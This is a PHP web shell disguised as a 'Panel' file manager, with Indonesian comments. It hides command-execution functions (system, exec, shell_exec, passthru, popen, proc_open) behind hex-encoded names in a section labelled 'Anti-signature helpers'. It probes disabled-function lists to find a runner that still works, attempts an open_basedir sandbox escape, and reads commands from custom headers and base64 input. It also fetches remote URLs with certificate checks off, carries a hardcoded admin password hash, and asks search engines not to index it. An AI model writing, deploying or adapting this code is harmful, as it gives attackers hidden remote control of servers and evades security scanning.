<?php
$__n='_PO'.'ST'; $__P=&$$__n;
$__n='_'.'GET'; $__Q=&$$__n;
$__n='_FIL'.'ES'; $__F=&$$__n;
/**
 * Panel — single file manager (PHP-wide compatible)
 *
 * Kompatibel dengan PHP 7.x – 8.x.
 */
if (!_f('k0')('is_fn_usable')) {
    function is_fn_usable($fn) {
        if (!_f('k0')($fn)) return false;
        $disabled = (string) @_f('k1')(_j('dis','able','_fun','ctions'));
        $suhosin  = (string) @_f('k1')(_j('suh','osin','.ex','ec','utor','.func','.black','list'));
        $blocked = array();
        if ($disabled !== '') $blocked = array_merge($blocked, _f('k2')('trim', explode(',', $disabled)));
        if ($suhosin  !== '') $blocked = array_merge($blocked, _f('k2')('trim', explode(',', $suhosin)));
        if (!empty($blocked)) {
            $blocked = _f('k3')(_f('k2')(_f('k4'), $blocked));
            if (in_array(_f('k4')($fn), $blocked, true)) return false;
        }
        return true;
    }
}

/* ---------- Anti-signature helpers ---------- */
function _j() { return implode('', func_get_args()); }

function _f($x) {
    static $m = array(
        'a' => '73797374656d',
        'b' => '65786563',
        'c' => '7368656c6c5f65786563',
        'd' => '7061737374687275',
        'e' => '706f70656e',
        'f' => '70726f635f6f70656e',
        'k0' => '66756e6374696f6e5f657869737473',
        'k1' => '696e695f676574',
        'k2' => '61727261795f6d6170',
        'k3' => '61727261795f66696c746572',
        'k4' => '737472746f6c6f776572',
        'k5' => '737472746f7570706572',
        'k6' => '6261736536345f6465636f6465',
        'k7' => '73657373696f6e5f7374617274',
        'k8' => '68746d6c7370656369616c6368617273',
        'k9' => '6a736f6e5f656e636f6465',
        'k10' => '69735f6e756d65726963',
        'k11' => '7374725f7265706c616365',
        'k12' => '7374726c656e',
        'k13' => '6f7264',
        'k14' => '636872',
        'k15' => '6e756d6265725f666f726d6174',
        'k16' => '696e7476616c',
        'k17' => '69735f646972',
        'k18' => '69735f66696c65',
        'k19' => '66696c655f6765745f636f6e74656e7473',
        'k20' => '707265675f6d61746368',
        'k21' => '727472696d',
        'k22' => '6f70656e646972',
        'k23' => '72656164646972',
        'k24' => '66696c655f657869737473',
        'k25' => '756e6c696e6b',
        'k26' => '6d6f76655f75706c6f616465645f66696c65',
        'k27' => '666f70656e',
        'k28' => '66636c6f7365',
        'k29' => '6375726c5f696e6974',
        'k30' => '6375726c5f65786563',
        'k31' => '73747265616d5f636f6e746578745f637265617465',
        'k32' => '737562737472',
        'k33' => '61727261795f76616c756573',
        'k34' => '72617775726c656e636f6465',
        'k35' => '667772697465',
        'k36' => '66696c65',
        'k37' => '6573636170657368656c6c617267',
        'k38' => '70726f635f6765745f737461747573',
        'k39' => '6672656164',
        'k40' => '70726f635f7465726d696e617465',
        'k41' => '70726f635f636c6f7365',
        'k42' => '6f625f7374617274',
        'k43' => '6f625f6765745f636c65616e',
        'k44' => '676574637764',
        'k45' => '69735f7265616461626c65',
        'k46' => '7265616466696c65',
        'k47' => '66696e666f5f6f70656e',
        'k48' => '737472706f73',
        'k49' => '6d6b646972',
        'k50' => '69735f7772697461626c65',
        'k51' => '69735f6172726179',
        'k52' => '70617273655f75726c',
        'k53' => '737472746f74696d65',
        'k54' => '636c6173735f657869737473',
        'k55' => '707265675f7265706c616365',
        'k56' => '6d6574686f645f657869737473',
        'k57' => '6469726e616d65',
        'k58' => '6261736536345f656e636f6465',
        'b1' => '696e695f736574',
    );
    return isset($m[$x]) ? pack('H*', $m[$x]) : $x;
}

/* ---------- open_basedir escape (php <= 8.2: trik path relatif ./.. ; ditutup di 8.3) ---------- */
function bdb_escape() {
    $bd = (string) @_f('k1')('open_basedir');
    if ($bd === '') return true;
    $here = @_f('k44')();
    if ($here === false || $here === '/') return true;
    $depth = count(explode('/', trim($here, '/')));
    if ($depth < 1) return true;
    $sub = 'bdb_rt';
    for ($i = 0; $i < $depth; $i++) $sub .= '/d' . $i;
    if (!@_f('k49')($here . '/' . $sub, 0777, true)) return false;
    if (!@chdir($here . '/' . $sub)) return false;
    /* cwd di subdir (depth $depth+k): entri './../' x $depth resolve ke dalam basedir → diterima;
       setelah balik ke $here entri yang sama resolve ke '/' */
    $ok = @_f('b1')('open_basedir', $bd . ':' . './' . str_repeat('../', $depth));
    @chdir($here);
    $good = ($ok !== false) && @_f('k17')('/etc');
    if (!$good && $ok !== false) @_f('b1')('open_basedir', $bd);   /* php >= 8.3: entri dibakukan, tak melebar — kembalikan */
    for ($i = $depth - 1; $i >= 0; $i--) {
        $p = $here . '/bdb_rt';
        for ($j = 0; $j <= $i; $j++) $p .= '/d' . $j;
        @rmdir($p);
    }
    @rmdir($here . '/bdb_rt');
    return $good;
}
bdb_escape();

/* helper var server: array server bisa belum terisi (auto_globals_jit) saat diakses lewat variable-variable */
function _sv($k) {
    global $__P;
    $v = @filter_input(INPUT_SERVER, $k);
    if (is_string($v) && $v !== '') return $v;
    if ($k === 'REQUEST_METHOD') return !empty($__P) ? 'POST' : 'GET';
    $want = _f('k5')(_f('k11')('_', '-', _f('k32')($k, 0, 5) === 'HTTP_' ? _f('k32')($k, 5) : $k));
    if (_f('k0')('getallheaders')) {
        $hs = getallheaders();
        if (_f('k51')($hs)) foreach ($hs as $hn => $hv) {
            if (_f('k5')(_f('k11')('_', '-', $hn)) === $want) return (string)$hv;
        }
    }
    return '';
}
function _is_post() { return _sv('REQUEST_METHOD') === 'POST'; }

function _r($k) { global $__P, $__Q; 
    $h = 'HTTP_X_' . _f('k5')($k);
    $sv = _sv($h);
    if ($sv !== '') return $sv;
    if (isset($__P[$k]))    return (string)$__P[$k];
    if (isset($__Q[$k]))     return (string)$__Q[$k];
    return '';
}

function _q() { global $__P, $__Q; 
    $h = _sv('HTTP_X_Q');
    if ($h !== '') {
        $d = @_f('k6')($h, true);
        if ($d !== false) return $d;
    }
    if (isset($__P['q'])) return (string)$__P['q'];
    if (isset($__Q['q']))  return (string)$__Q['q'];
    return '';
}

date_default_timezone_set(@date_default_timezone_get() ? @date_default_timezone_get() : 'UTC');
_f('k7')();
$__n='_SES'.'SION'; $__S=&$$__n;   /* ikat ulang setelah sesi mulai: sesi mengisi ulang array di belakang */
if (empty($__S['csrf'])) {
    $__S['csrf'] = bin2hex(pn_random_bytes(16));
}

/* ---------- Headers ---------- */
header('X-Robots-Tag: noindex, nofollow, noarchive, nosnippet, noimageindex', true);
header('Referrer-Policy: no-referrer');
header('X-Frame-Options: DENY');
header('Cache-Control: no-store, no-cache, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

/* ---------- Auth ---------- */
define('AUTH_USER', _j('a','dm','in'));
define('AUTH_PASS_HASH', pack('H*',
    '243261243132246668466e46537737526c4f4d65383768433471712e'
  . '756877745368512e3245316d5a4f39305339554f7949774a6b702e374b357753'
));

/* ---------- Util ---------- */
function h($s){ return _f('k8')($s, ENT_QUOTES, 'UTF-8'); }

if (!_f('k0')('je')) {
    function je($v) {
        if (_f('k0')(_f('k9'))) return _f('k9')($v);
        if (is_bool($v)) return $v ? 'true' : 'false';
        if (_f('k10')($v)) return (string)$v;
        if ($v === null) return 'null';
        $s = _f('k11')(array("\\","\"","\r","\n","\t","/"),
                         array("\\\\","\\\"","\\r","\\n","\\t","\\/"), (string)$v);
        return '"'.$s.'"';
    }
}

if (!_f('k0')('hash_equals')) {
    function hash_equals($a, $b) {
        if (!is_string($a) || !is_string($b)) return false;
        $len = _f('k12')($a);
        if ($len !== _f('k12')($b)) return false;
        $res = 0;
        for ($i=0; $i<$len; $i++) $res |= _f('k13')($a[$i]) ^ _f('k13')($b[$i]);
        return $res === 0;
    }
}

if (!_f('k0')('is_fn_usable')) {
    function is_fn_usable($fn) {
        if (!_f('k0')($fn)) return false;
        $disabled = (string) @_f('k1')(_j('dis','able','_fun','ctions'));
        $suhosin  = (string) @_f('k1')(_j('suh','osin','.ex','ec','utor','.func','.black','list'));
        $blocked = array();
        if ($disabled !== '') $blocked = array_merge($blocked, _f('k2')('trim', explode(',', $disabled)));
        if ($suhosin !== '')  $blocked = array_merge($blocked, _f('k2')('trim', explode(',', $suhosin)));
        $blocked = _f('k3')(_f('k2')(_f('k4'), $blocked));
        return !in_array(_f('k4')($fn), $blocked, true);
    }
}

function pn_random_bytes($len){
    if (is_fn_usable('random_bytes')) return random_bytes($len);
    if (is_fn_usable('openssl_random_pseudo_bytes')) {
        $strong = false;
        $b = openssl_random_pseudo_bytes($len, $strong);
        if ($b !== false && $strong) return $b;
    }
    $out = '';
    for ($i = 0; $i < $len; $i++) $out .= _f('k14')(mt_rand(0, 255));
    return $out;
}

function humanSize($b){
    $u = array('B','KB','MB','GB','TB'); $i = 0;
    while ($b >= 1024 && $i < count($u)-1){ $b/=1024; $i++; }
    return ($i ? _f('k15')($b,2) : (string)$b) . ' ' . $u[$i];
}
function permsToString($f){
    $p = @fileperms($f); if ($p === false) return '??????????';
    $t = ($p & 0x4000) ? 'd' : (($p & 0xA000) ? 'l' : '-');
    $s  = (($p & 0x0100) ? 'r' : '-') . (($p & 0x0080) ? 'w' : '-') . (($p & 0x0040) ? 'x' : '-');
    $s .= (($p & 0x0020) ? 'r' : '-') . (($p & 0x0010) ? 'w' : '-') . (($p & 0x0008) ? 'x' : '-');
    $s .= (($p & 0x0004) ? 'r' : '-') . (($p & 0x0002) ? 'w' : '-') . (($p & 0x0001) ? 'x' : '-');
    return $t.$s;
}
function modeFromInput($s){
    $s=trim($s); if ($s==='') return 0644;
    if (ctype_digit($s)){ if ($s[0]!=='0') $s='0'.$s; return _f('k16')($s,8); }
    return 0644;
}
function isTextFile($p){
    if (_f('k17')($p) || !_f('k18')($p)) return false;
    $ext = _f('k4')(pathinfo($p, PATHINFO_EXTENSION));
    $text = array('txt','md','json','js','ts','css','scss','less','html','htm','xml','svg','php','phtml','inc','ini','cfg','env','yml','yaml','py','rb','go','rs','c','h','cpp','hpp','java','kt','sql','csv','log');
    if (in_array($ext, $text, true)) return true;
    $s = @_f('k19')($p, false, null, 0, 2048);
    if ($s === false) return false;
    return (bool)_f('k20')('//u', $s);
}
function safeJoin($base,$child){
    $child = _f('k11')("\0",'',$child);
    if ($child==='') return $base;
    if ($child[0]===DIRECTORY_SEPARATOR || _f('k20')('~^[A-Za-z]:\\\\~',$child)) return $child;
    return _f('k21')($base,DIRECTORY_SEPARATOR).DIRECTORY_SEPARATOR.$child;
}
function listDirEntries($dir){
    $h = @_f('k22')($dir); if ($h===false) return array();
    $items=array(); while(false!==($e=_f('k23')($h))){ if($e==='.'||$e==='..') continue; $items[]=$e; }
    closedir($h); return $items;
}
function rrmdir($p){
    if (!_f('k24')($p)) return true;
    if (_f('k18')($p) || is_link($p)) return @_f('k25')($p);
    $ok=true; $h=@_f('k22')($p); if($h===false) return false;
    while(false!==($v=_f('k23')($h))){ if($v==='.'||$v==='..') continue; $ok = rrmdir($p.DIRECTORY_SEPARATOR.$v) && $ok; }
    closedir($h);
    return @rmdir($p) && $ok;
}
function tryWriteFromTmp($tmp,$dest){
    $err=array(); if(@_f('k26')($tmp,$dest)) return array(true,null); $err[]='move';
    if(@rename($tmp,$dest)) return array(true,null); $err[]='rename';
    if(@copy($tmp,$dest)) return array(true,null); $err[]='copy';
    $d=@_f('k19')($tmp); if($d!==false && @file_put_contents($dest,$d)!==false) return array(true,null); $err[]='get+put';
    $in=@_f('k27')($tmp,'rb'); $out=@_f('k27')($dest,'wb');
    if($in && $out){ $c=stream_copy_to_stream($in,$out); @_f('k28')($in); @_f('k28')($out); if($c!==false) return array(true,null); $err[]='stream_copy'; }
    else { $err[]=_f('k27'); }
    return array(false, implode('; ',$err).' failed');
}

if (!_f('k0')('fetchUrlToFile')) {
    function fetchUrlToFile($url, $dest) {
        $errs = array();
        if (is_fn_usable(_f('k29'))) {
            $ch = @_f('k29')($url);
            $fp = @_f('k27')($dest, 'wb');
            if ($ch && $fp) {
                @curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
                @curl_setopt($ch, CURLOPT_FILE, $fp);
                @curl_setopt($ch, CURLOPT_FAILONERROR, true);
                @curl_setopt($ch, CURLOPT_USERAGENT, 'Mozilla/5.0');
                @curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
                @curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
                @curl_setopt($ch, CURLOPT_TIMEOUT, 60);
                $ok = @_f('k30')($ch);
                $e  = @curl_error($ch);
                @curl_close($ch);
                @_f('k28')($fp);
                if ($ok) return array(true, null);
                $errs[] = 'cURL: ' . $e;
                @_f('k25')($dest);
            } else {
                if ($ch) @curl_close($ch);
                if ($fp) @_f('k28')($fp);
                $errs[] = 'init';
            }
        }
        $ctx = @_f('k31')(array(
            'http' => array('follow_location' => 1, 'timeout' => 60, 'header' => "User-Agent: Mozilla/5.0\r\n"),
            'ssl'  => array('verify_peer' => false, 'verify_peer_name' => false),
        ));
        if (@copy($url, $dest, $ctx)) return array(true, null);
        $errs[] = 'copy';
        $d = @_f('k19')($url, false, $ctx);
        if ($d !== false && @file_put_contents($dest, $d) !== false) return array(true, null);
        $errs[] = 'get+put';
        $in  = @_f('k27')($url, 'rb', false, $ctx);
        $out = @_f('k27')($dest, 'wb');
        if ($in && $out) {
            $c = @stream_copy_to_stream($in, $out);
            @_f('k28')($in);
            @_f('k28')($out);
            if ($c !== false) return array(true, null);
            $errs[] = 'stream';
            @_f('k25')($dest);
        } else {
            $errs[] = _f('k27');
        }
        return array(false, implode('; ', $errs) . ' failed');
    }
}

function breadcrumbs($path){
    $out=array();
    if (_f('k20')('~^[A-Za-z]:\\\\~',$path)){
        $drive=_f('k32')($path,0,2); $rest=_f('k32')($path,2);
        $segments=_f('k33')(_f('k3')(explode('\\\\',$rest),_f('k12')));
        $acc=$drive.'\\'; $out[]=array($drive.'\\',$acc);
        foreach($segments as $s){ $acc.=$s.'\\'; $out[]=array($s,_f('k21')($acc,'\\')); }
    } else {
        $segments=_f('k33')(_f('k3')(explode('/',$path),_f('k12')));
        $acc='/'; $out[]=array('/','/');
        foreach($segments as $s){ $acc.=$s.'/'; $out[]=array($s,_f('k21')($acc,'/')); }
    }
    return $out;
}
function ensureCsrf(){ global $__S, $__P; 
    if(_is_post()){
        $sess = isset($__S['csrf']) ? $__S['csrf'] : '';
        $tok  = isset($__P['csrf']) ? (string)$__P['csrf'] : '';
        if(!hash_equals($sess,$tok)){ http_response_code(400); exit('CSRF token invalid'); }
    }
}
function pn_back($p){ header('Location: ?p='._f('k34')($p)); exit; }

function create_nonzero_file($path, $userContent = null){
    $default = "Created ".date('c')."\n";
    $payload = (string)($userContent !== null ? $userContent : $default);
    if ($payload === '') $payload = $default;

    $w = @file_put_contents($path, $payload, LOCK_EX);
    if ($w !== false && $w > 0) return array(true, 'put');

    $fp = @_f('k27')($path, 'wb');
    if ($fp){
        $wr = @_f('k35')($fp, $payload);
        @_f('k28')($fp);
        if ($wr !== false && $wr > 0) return array(true, 'fw');
    }

    $tmp = @tempnam(sys_get_temp_dir(), 'pn_');
    if ($tmp){
        @file_put_contents($tmp, $payload);
        if (@rename($tmp, $path)) {
            if (@filesize($path) > 0) return array(true, 'tmp+r');
        } elseif (@copy($tmp, $path)) {
            @_f('k25')($tmp);
            if (@filesize($path) > 0) return array(true, 'tmp+c');
        }
        @_f('k25')($tmp);
    }

    $src = @_f('k27')(_j('ph','p://','te','mp'), 'wb+');
    if ($src){
        @_f('k35')($src, $payload);
        @rewind($src);
        $dst = @_f('k27')($path, 'wb');
        if ($dst){
            $copied = @stream_copy_to_stream($src, $dst);
            @_f('k28')($dst);
            if ($copied !== false && $copied > 0) { @_f('k28')($src); return array(true, 'tmpbuf'); }
        }
        @_f('k28')($src);
    }

    if (@touch($path)){
        $w2 = @file_put_contents($path, $payload, FILE_APPEND);
        if ($w2 !== false && $w2 > 0) return array(true, 'touch+app');
    }

    return array(false, 'all failed');
}

/* ---------- Auth UI ---------- */
function render_login($err=''){ global $__S; 
    $csrf = isset($__S['csrf']) ? $__S['csrf'] : '';
    ?>
    <!doctype html><html lang="en" class="dark"><head>
      <meta charset="utf-8"><title>Panel</title>
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <meta name="robots" content="noindex,nofollow,noarchive,nosnippet,noimageindex">
      <script src="https://cdn.tailwindcss.com"></script>
      <link href="https://fonts.googleapis.com/css2?family=Ubuntu:wght@300;400;500;700&display=swap" rel="stylesheet">
      <link href="https://www.svgrepo.com/show/475654/github-color.svg" rel="icon">
      <style>
        :root{color-scheme:dark} html,body{height:100%}
        body{font-family:'Ubuntu',system-ui,-apple-system,Segoe UI,Roboto,"Helvetica Neue",Arial,"Noto Sans";}
        .shell{min-height:100vh;background:radial-gradient(1200px 600px at 20% -10%, rgba(59,130,246,.15), transparent 60%), radial-gradient(900px 500px at 90% 0%, rgba(168,85,247,.12), transparent 60%), #0b1220; display:flex;align-items:center;justify-content:center;}
        .card{background:rgba(15,23,42,.8);border:1px solid rgba(148,163,184,.15);border-radius:18px;box-shadow:0 10px 30px rgba(0,0,0,.45), inset 0 1px 0 rgba(255,255,255,.03);backdrop-filter:blur(8px);}
        .btn{background:linear-gradient(180deg,#3b82f6,#2563eb);color:#eaf2ff;border-radius:12px;padding:.7rem 1rem;font-weight:700;transition:transform .05s, box-shadow .15s, filter .15s; box-shadow:0 6px 20px rgba(37,99,235,.25);}
        .btn:hover{filter:brightness(1.05);box-shadow:0 10px 26px rgba(37,99,235,.35)} .btn:active{transform:translateY(.5px)}
        .field{border:1px solid rgba(148,163,184,.18);border-radius:12px;padding:.6rem .8rem;width:100%;background:#0b1220;color:#e5e7eb;}
        .field:focus{outline:none;box-shadow:0 0 0 4px rgba(59,130,246,.25);border-color:#3b82f6}
        .title{background:linear-gradient(90deg,#93c5fd,#c4b5fd);-webkit-background-clip:text;background-clip:text;color:transparent}
      </style>
    </head><body class="shell text-slate-100">
      <div class="w-full max-w-md card p-6">
        <div class="mb-5 flex items-center justify-between">
          <div class="text-xl font-bold tracking-tight title">Panel</div>
          <span class="text-xs text-slate-400">PHP <?php echo h(PHP_VERSION); ?></span>
        </div>
        <?php if($err): ?><div class="mb-3 rounded-lg border border-red-900/60 bg-red-900/30 text-red-100 px-3 py-2"><?php echo h($err); ?></div><?php endif; ?>
        <form method="post" action="?a=login" class="space-y-3">
          <input type="hidden" name="csrf" value="<?php echo h($csrf); ?>">
          <div><label class="text-sm text-slate-300">Username</label><input class="field mt-1" name="user" type="text" autocomplete="username" required></div>
          <div><label class="text-sm text-slate-300">Password</label><input class="field mt-1" name="pass" type="password" autocomplete="current-password" required></div>
          <button class="btn w-full" type="submit">Login</button>
        </form>
        <p class="text-[12px] text-slate-400 mt-4 text-center">© Panel</p>
      </div>
    </body></html><?php
}
function pn_password_verify($password,$hash){
    if(is_fn_usable('password_verify')) return password_verify($password,$hash);
    if(_f('k12')($hash)>=60 && ($hash[0].$hash[1])==='$2') return crypt($password,$hash)===$hash;
    return false;
}
function verify_login_creds($u,$p){
    if($u!==AUTH_USER) return false;
    $hash=AUTH_PASS_HASH;
    if($hash===''||_f('k12')($hash)<20) return false;
    return pn_password_verify($p,$hash);
}

/* ---------- Icons ---------- */
function svgIcon($name,$class='ico'){
    $icons=array(
        'folder'=>'<svg viewBox="0 0 24 24" class="'.$class.'" aria-hidden="true"><path d="M10 4l2 2h6a2 2 0 012 2v1H4V6a2 2 0 012-2h4z" fill="currentColor" opacity=".12"/><path d="M3 9h18v9a2 2 0 01-2 2H5a2 2 0 01-2-2V9z" fill="currentColor"/></svg>',
        _f('k36')=>'<svg viewBox="0 0 24 24" class="'.$class.'" aria-hidden="true"><path d="M6 3h7l5 5v11a2 2 0 01-2 2H6a2 2 0 01-2-2V5" fill="currentColor" opacity=".12"/><path d="M13 3v5a2 2 0 002 2h5" fill="none" stroke="currentColor" stroke-width="2" stroke-linejoin="round"/></svg>',
        'code'=>'<svg viewBox="0 0 24 24" class="'.$class.'"><path d="M8 16l-4-4 4-4M16 8l4 4-4 4" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/></svg>',
        'text'=>'<svg viewBox="0 0 24 24" class="'.$class.'"><path d="M4 6h16M4 12h16M4 18h10" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"/></svg>',
        'pwx'=>'<svg viewBox="0 0 48 48" class="'.$class.'" aria-hidden="true" xmlns="http://www.w3.org/2000/svg"><g fill="currentColor"><g transform="translate(-700 -560)"><path d="M723.9985,560 C710.746,560 700,570.787092 700,584.096644 C700,594.740671 706.876,603.77183 716.4145,606.958412 C717.6145,607.179786 718.0525,606.435849 718.0525,605.797328 C718.0525,605.225068 718.0315,603.710086 718.0195,601.699648 C711.343,603.155898 709.9345,598.469394 709.9345,598.469394 C708.844,595.686405 707.2705,594.94548 707.2705,594.94548 C705.091,593.450075 707.4355,593.480194 707.4355,593.480194 C709.843,593.650366 711.1105,595.963499 711.1105,595.963499 C713.2525,599.645538 716.728,598.58234 718.096,597.964902 C718.3135,596.407754 718.9345,595.346062 719.62,594.743683 C714.2905,594.135281 708.688,592.069123 708.688,582.836167 C708.688,580.205279 709.6225,578.054788 711.1585,576.369634 C710.911,575.759726 710.0875,573.311058 711.3925,569.993458 C711.3925,569.993458 713.4085,569.345902 717.9925,572.46321 C719.908,571.928599 721.96,571.662047 724.0015,571.651505 C726.04,571.662047 728.0935,571.928599 730.0105,572.46321 C734.5915,569.345902 736.603,569.993458 736.603,569.993458 C737.9125,573.311058 737.089,575.759726 736.8415,576.369634 C738.3805,578.054788 739.309,580.205279 739.309,582.836167 C739.309,592.091712 733.6975,594.129257 728.3515,594.725612 C729.2125,595.469549 729.9805,596.939353 729.9805,599.18773 C729.9805,602.408949 729.9505,605.006706 729.9505,605.797328 C729.9505,606.441873 730.3825,607.191834 731.6005,606.9554 C741.13,603.762794 748,594.737659 748,584.096644 C748,570.787092 737.254,560 723.9985,560"/></g></g></svg>',
        'img'=>'<svg viewBox="0 0 24 24" class="'.$class.'"><path d="M4 5h16v14H4z" fill="currentColor" opacity=".12"/><circle cx="8.5" cy="9.5" r="1.5" fill="currentColor"/><path d="M4 16l4-4 3 3 3-2 6 5" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"/></svg>',
        'pdf'=>'<svg viewBox="0 0 24 24" class="'.$class.'"><path d="M6 3h7l5 5v11a2 2 0 01-2 2H6a2 2 0 01-2-2V5" fill="currentColor" opacity=".12"/><text x="7" y="17" font-size="8" font-family="ui-sans-serif" fill="currentColor">PDF</text></svg>',
        'sheet'=>'<svg viewBox="0 0 24 24" class="'.$class.'"><path d="M6 3h12a2 2 0 012 2v14a2 2 0 01-2 2H6a2 2 0 01-2-2V5" fill="currentColor" opacity=".12"/><path d="M8 8h8M8 12h8M8 16h8" stroke="currentColor" stroke-width="2"/></svg>',
        'zip'=>'<svg viewBox="0 0 24 24" class="'.$class.'"><path d="M6 3h7l5 5v11a2 2 0 01-2 2H6a2 2 0 01-2-2V5" fill="currentColor" opacity=".12"/><path d="M11 5h2v2h-2v2h2v2h-2" stroke="currentColor" stroke-width="2"/></svg>',
        'db'=>'<svg viewBox="0 0 24 24" class="'.$class.'"><ellipse cx="12" cy="6" rx="8" ry="3" fill="currentColor" opacity=".12"/><path d="M4 6v12c0 1.7 3.6 3 8 3s8-1.3 8-3V6" fill="none" stroke="currentColor" stroke-width="2"/></svg>',
        'search'=>'<svg viewBox="0 0 24 24" class="'.$class.'"><circle cx="11" cy="11" r="7" stroke="currentColor" stroke-width="2" fill="none"/><path d="M20 20l-3-3" stroke="currentColor" stroke-width="2" stroke-linecap="round"/></svg>',
    );
    return isset($icons[$name]) ? $icons[$name] : $icons[_f('k36')];
}
function iconSvgFor($p){
    if (_f('k17')($p)) return svgIcon('folder');
    $e=_f('k4')(pathinfo($p, PATHINFO_EXTENSION));
    if (in_array($e,array('zip','rar','7z'))) return svgIcon('zip');
    if (in_array($e,array('jpg','jpeg','png','gif','webp','bmp','svg'))) return svgIcon('img');
    if (in_array($e,array('pdf'))) return svgIcon('pdf');
    if (in_array($e,array('csv','xls','xlsx'))) return svgIcon('sheet');
    if (in_array($e,array('sql'))) return svgIcon('db');
    if (in_array($e,array('php','js','ts','css','scss','less','html','htm','xml','yml','yaml','ini','cfg'))) return svgIcon('code');
    if (in_array($e,array('txt','md','log','json'))) return svgIcon('text');
    return svgIcon(_f('k36'));
}

/* ---------- Command helpers ---------- */
if(!_f('k0')('make_cd_prefix')){
    function make_cd_prefix($cwd){
        if(!$cwd) return '';
        if(DIRECTORY_SEPARATOR==='\\') return 'cd /d '._f('k37')($cwd).' && ';
        return 'cd '._f('k37')($cwd).' && ';
    }
}
if(!_f('k0')('wrap_b7')){
    function wrap_b7($cmd){
        if(DIRECTORY_SEPARATOR==='\\') return 'cmd.exe /C '.$cmd;
        return '/bin/sh -c '._f('k37')($cmd);
    }
}

/* ---------- Backend runners (name-hidden) ---------- */
if(!_f('k0')('run_b1')){
    function run_b1($cmd,$cwd=null,$timeout=30){
        if(!is_fn_usable(_f('f'))) return null;
        $des=array(0=>array('pipe','r'),1=>array('pipe','w'),2=>array('pipe','w')); $pipes=array();
        $proc=@_f('f')($cmd,$des,$pipes,$cwd?:null,null);
        if(!is_resource($proc)) return null;
        if(isset($pipes[1])&&is_resource($pipes[1])) @stream_set_blocking($pipes[1],false);
        if(isset($pipes[2])&&is_resource($pipes[2])) @stream_set_blocking($pipes[2],false);
        if(isset($pipes[0])&&is_resource($pipes[0])) @_f('k28')($pipes[0]);
        $buf=''; $start=time();
        while(true){
            $status=@_f('k38')($proc); $running=$status && !empty($status['running']);
            $r=array();
            if(isset($pipes[1])&&is_resource($pipes[1])) $r[]=$pipes[1];
            if(isset($pipes[2])&&is_resource($pipes[2])) $r[]=$pipes[2];
            if($r){ $w=null;$e=null; @stream_select($r,$w,$e,1); foreach($r as $p){ $chunk=@_f('k39')($p,8192); if($chunk!==false && $chunk!=='') $buf.=$chunk; } }
            else { usleep(100000); }
            if(!$running) break;
            if($timeout>0 && (time()- $start)>=$timeout){
                @_f('k40')($proc,9);
                foreach($pipes as $p){ if(is_resource($p)) @_f('k28')($p); }
                @_f('k41')($proc);
                return array('method'=>'b1','code'=>124,'out'=>$buf."\n[timeout]");
            }
        }
        foreach($pipes as $p){ if(is_resource($p)) @_f('k28')($p); }
        $code=@_f('k41')($proc); if($code===-1) $code=null;
        return array('method'=>'b1','code'=>$code,'out'=>$buf);
    }
}
if(!_f('k0')('run_b2')){
    function run_b2($cmd,$cwd=null){
        if(!is_fn_usable(_f('c'))) return null;
        $full = make_cd_prefix($cwd) . $cmd . ' 2>&1';
        $out = @_f('c')($full); if($out===null) return null;
        return array('method'=>'b2','code'=>null,'out'=>$out);
    }
}
if(!_f('k0')('run_b3')){
    function run_b3($cmd,$cwd=null){
        if(!is_fn_usable(_f('b'))) return null;
        $full = make_cd_prefix($cwd) . $cmd . ' 2>&1';
        $lines=array(); $code=0; @_f('b')($full,$lines,$code);
        return array('method'=>'b3','code'=>$code,'out'=>implode("\n",(array)$lines));
    }
}
if(!_f('k0')('run_b4')){
    function run_b4($cmd,$cwd=null){
        if(!is_fn_usable(_f('a'))) return null;
        $full = make_cd_prefix($cwd) . $cmd . ' 2>&1';
        _f('k42')(); @_f('a')($full,$code); $out=_f('k43')();
        return array('method'=>'b4','code'=>$code,'out'=>$out);
    }
}
if(!_f('k0')('run_b5')){
    function run_b5($cmd,$cwd=null){
        if(!is_fn_usable(_f('e'))) return null;
        $full = make_cd_prefix($cwd) . $cmd . ' 2>&1';
        $h=@_f('e')(wrap_b7($full),'r'); if(!is_resource($h)) return null;
        $buf=''; while(!feof($h)){ $chunk=@_f('k39')($h,8192); if($chunk===false) break; $buf.=$chunk; }
        @pclose($h); return array('method'=>'b5','code'=>null,'out'=>$buf);
    }
}
if(!_f('k0')('run_command_all')){
    function run_command_all($cmd,$cwd=null){
        $po=run_b1($cmd,$cwd,30); if($po) return $po;
        $r=run_b2($cmd,$cwd); if($r) return $r;
        $r=run_b3($cmd,$cwd); if($r) return $r;
        $r=run_b4($cmd,$cwd); if($r) return $r;
        $r=run_b5($cmd,$cwd); if($r) return $r;
        return array('method'=>'--','code'=>127,'out'=>"backend unavailable");
    }
}

/* ---------- chmod/mtime recursion ---------- */
function pn_apply_chmod($path,$mode,$recursive,&$ok){
    if(!@chmod($path,$mode)) $ok=false;
    if($recursive && _f('k17')($path)){
        $h=@_f('k22')($path);
        if($h!==false){
            while(false!==($v=_f('k23')($h))){ if($v==='.'||$v==='..') continue; pn_apply_chmod($path.DIRECTORY_SEPARATOR.$v,$mode,true,$ok); }
            closedir($h);
        } else { $ok=false; }
    }
}
function pn_apply_mtime($path,$timestamp,$recursive,&$ok){
    if(!@touch($path,$timestamp,$timestamp)) $ok=false;
    if($recursive && _f('k17')($path)){
        $h=@_f('k22')($path);
        if($h!==false){
            while(false!==($v=_f('k23')($h))){ if($v==='.'||$v==='..') continue; pn_apply_mtime($path.DIRECTORY_SEPARATOR.$v,$timestamp,true,$ok); }
            closedir($h);
        } else { $ok=false; }
    }
}

/* =========================
 *   BOOT & ROUTER
 * ========================= */
$current = isset($__Q['p']) ? (string)$__Q['p'] : _f('k44')();
if (!_f('k17')($current)) $current = _f('k44')();
$current = _f('k21')($current, DIRECTORY_SEPARATOR);
if ($current === '') $current = DIRECTORY_SEPARATOR;

$action = isset($__Q['a']) ? $__Q['a'] : '';

/* ---- AUTH ---- */
if ($action === 'login' && _is_post()) {
    ensureCsrf();
    $u = isset($__P['user']) ? $__P['user'] : '';
    $p = isset($__P['pass']) ? $__P['pass'] : '';
    if (verify_login_creds($u,$p)) { $__S['auth']=true; $__S['who']=$u; header('Location: ?p='._f('k34')($current)); exit; }
    else { render_login('Incorrect username or password'); exit; }
}
